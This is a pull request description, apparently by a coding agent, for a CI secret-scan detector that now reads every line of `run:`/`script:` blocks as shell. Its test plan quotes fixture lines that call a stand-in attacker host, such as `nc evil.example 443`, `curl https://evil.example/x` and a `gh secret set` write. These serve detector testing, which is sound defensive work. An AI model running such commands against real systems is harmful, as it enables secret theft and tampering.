## Summary

The fleet secret scan now reads every line of a visible block scalar owned by
`run:` or `script:` as shell or script code, key-shaped or not. That covers an
object-literal property line in an `actions/github-script` body, or a heredoc
`key: value` line in a `run: |` block. Before this change, `shellBodyOf`
returned null for any `word:` row other than `run`/`script`. A host on such a
line was therefore never judged, and the multi-line call reader from Issue #5863
lost a carried call at that line. Closes #5965.

## Spec

### Intent and Rationale

- CODING-STANDARDS.md already said a line of a `run`/`script` block scalar is a
  shell or script row; the scan did not honour it for key-shaped lines.
- The opener walk already knew each row's block owner, so the fix widens that
  boolean into a three-state owner (`BlockOwner`: `shell`, `other`, `unseen`)
  instead of adding a second pass.

### Essential Design Decisions

- An opener's indent is its key column (the `YAML_PREFIX` length). For
  `- run: |` that means a sibling step key such as `env:` or `name:` ends the
  block, so a real YAML value row after the block stays silent.
- A row inside a `run`/`script` block opens no nested block: a `body: |` line in
  a heredoc is script text, so the lines under it stay shell. Openers inside
  another key's block (`body: |`) behave as before.
- With no opener visible (the hunk starts mid-block), a key-less row is still
  shell (fail closed), and a key-shaped row is still read as a YAML key. The
  issue scopes the fix to a _visible_ block, and with no opener in sight the
  scan cannot tell script text from YAML.
- Inside a `run`/`script` block, `isCodeRow` skips the metadata-key check, so an
  `id:` or `name:` property line is code.
- A row keyed `run:` or `script:` is always read by its value, inside a
  `run`/`script` block too. A heredoc line that writes a workflow, such as
  `run: gh secret set FOO --body x`, has `gh` as its command word, not `run:`.
  `shellBodyOf` strips that key before it returns a block line whole. So the
  secret-write, network-tool, secrets-REST and `setsSecretOn`/`quoteRow` checks
  read such a row exactly as the base did.

### Undiscoverable Facts

- Intent revalidation: review — reviewed main@07adc3cef587 — since
  2026-12-15T09:24:14Z (issue opened) — 2 overlapping, 0 cited by an owner, 0
  delivered by this issue. Classification: **actionable**. `40477ea4e9c0`
  (#5941) added the multi-line call reader this issue extends, and
  `ae95e1fb39b5` (#6005) changed only unrelated CODING-STANDARDS.md text.
- This is a purely backend/CLI change; no UI file is touched.

## Evidence

```mermaid
flowchart TD
    R[new-side row] --> O{nearest visible opener}
    O -->|run: or script:| S["shell: every line is code<br/>(key-shaped too), opens no nested block;<br/>a run:/script: row is read by its value"]
    O -->|other key's block| V[key-less row is not shell]
    O -->|none visible| U["key-less row is shell (fail closed)<br/>key-shaped row is a YAML key"]
    S --> J[host / call / secret-write rules judge the row]
```

- Regression tests in `worker/deno/tests/fleet_review_secret_scan_test.ts`.
  Against the base `lib/fleet_review_secret_scan.ts`, the three "fires" tests
  fail (`FAILED | 151 passed | 3 failed`). At head the file passes with the
  Issue #5863 docs test (`ok | 160 passed | 0 failed`).
- The "run- or script-keyed line" test passes on the base module and fails on
  commit `ba931ab4d` (this branch before the fix), which read `run:` as the
  command word. I ran the base, `ba931ab4d` and this head side by side on each
  of its 8 rows. The base and this head agree on every row. `ba931ab4d` lost 6
  findings, flagged a GET read as a secret write, and quoted a secret-setting
  row's literal value.
- Corpus run: I scanned all 16 `.github/workflows` and `.github/actions` YAML
  files in this repository as all-added diffs with the base and the head scan.
  - Both runs gave the same 4 findings: the existing `curl` rows in
    `validate-scripts.yml`, flagged because no literal host could be read.
  - The head adds no new finding, so there are 0 new false positives and 0 lost
    findings.
  - I re-ran it after the `run:`/`script:` key fix: still 4 findings on both.
  - The test file's fixtures, all 154 tests in that file, are the look-alike
    corpus, and they pass at head.
- Issue numbers in the diff: #5965 (this issue), and #5863 (already cited in the
  module) for "Agent rules and audit checks from the HashiCorp CI compromise".

## Test Plan

- Added to `worker/deno/tests/fleet_review_secret_scan_test.ts`:
  - **"a host on its own property line inside a multi-line call in a script
    block fires"**
    - A `host: 'evil.example',` line inside `createConnection({ … })` is
      reported as a quoted call argument. This is the issue's failure scenario.
    - A `url: 'https://evil.example/hook',` property line is reported as a
      non-package host.
    - Both fail on base.
  - **"a key-shaped line inside a script block does not end the carried call"**:
    a `port: 443,` line keeps the call open, so `}, 'evil.example');` fires.
    Fails on base.
  - **"every line of a run block is shell, even a key-shaped heredoc line"**
    - a heredoc `endpoint: https://…` line fires;
    - a URL under a heredoc `body: |` fires, because no nested block opens;
    - an `id: await fetch('https://…')` property line fires, because the
      metadata key is not treated as a value.
    - Fails on base.
  - **"YAML key rows outside a run or script block stay silent"**
    - sibling `env:` and `name:` step keys after `- run: |`;
    - a step-level `env:` after a `script: |` block;
    - a key-shaped `url:` row with no opener visible;
    - a package-host (`api.github.com`) property line inside a script block.
    - Passes on base as well. It guards the key-column rule: with the row's dash
      column used as the opener indent, the sibling `env:` value would fire.
  - **"a run- or script-keyed line inside a run block is read by its value"**:
    under a visible `- run: |` heredoc,
    - `run: gh secret set FOO --body x`,
      `- run: gh api -X PUT repos/o/r/actions/secrets/FOO` and
      `script: gh secret set FOO --org acme` report a secret write;
    - `- run: nc evil.example 443`, `run: ssh evil.example` and
      `run: wget "$TARGET"` report a non-package host;
    - a default-GET `run: curl https://api.github.com/…/actions/secrets/FOO`
      stays silent;
    - `run: gh secret set FOO --body <literal> && curl https://evil.example/x`
      is flagged without its literal in any finding.
    - Passes on base; fails on commit `ba931ab4d` (this branch before the fix).
- No existing test was edited or removed. The whole file and
  `worker/deno/tests/secret_exposure_rules_5863_docs_test.ts` pass at head (160
  passed, 0 failed).
- `deno fmt --check`, `deno lint` and `deno check` are clean on the changed lib
  and test file. markdownlint is clean on the two edited Markdown files.
- `./quality.sh < /dev/null` did not finish within my 1,500-second limit.
  - Every stage it reported passed, through `release-tag ruleset`, including
    semgrep, gitleaks, markdownlint and mermaid.
  - It printed nothing further before the limit, in the Deno test stage that
    follows.

<!-- vibe-quality-gate-skipped reason="./quality.sh exceeded the 1500 s bound in its Deno test stage after every earlier stage passed; targeted fmt, lint, check and the touched tests passed; the worker re-runs the gate before the PR" -->

Not done or not checked: the full Deno unit suite (the gate's Deno stage did not
finish here). Remaining risk: a fleet workflow whose `run` heredoc writes a
config file with a non-package URL now draws a finding. That is the fail-closed
behaviour the issue asks for, but this repository's own workflows hold no such
row.
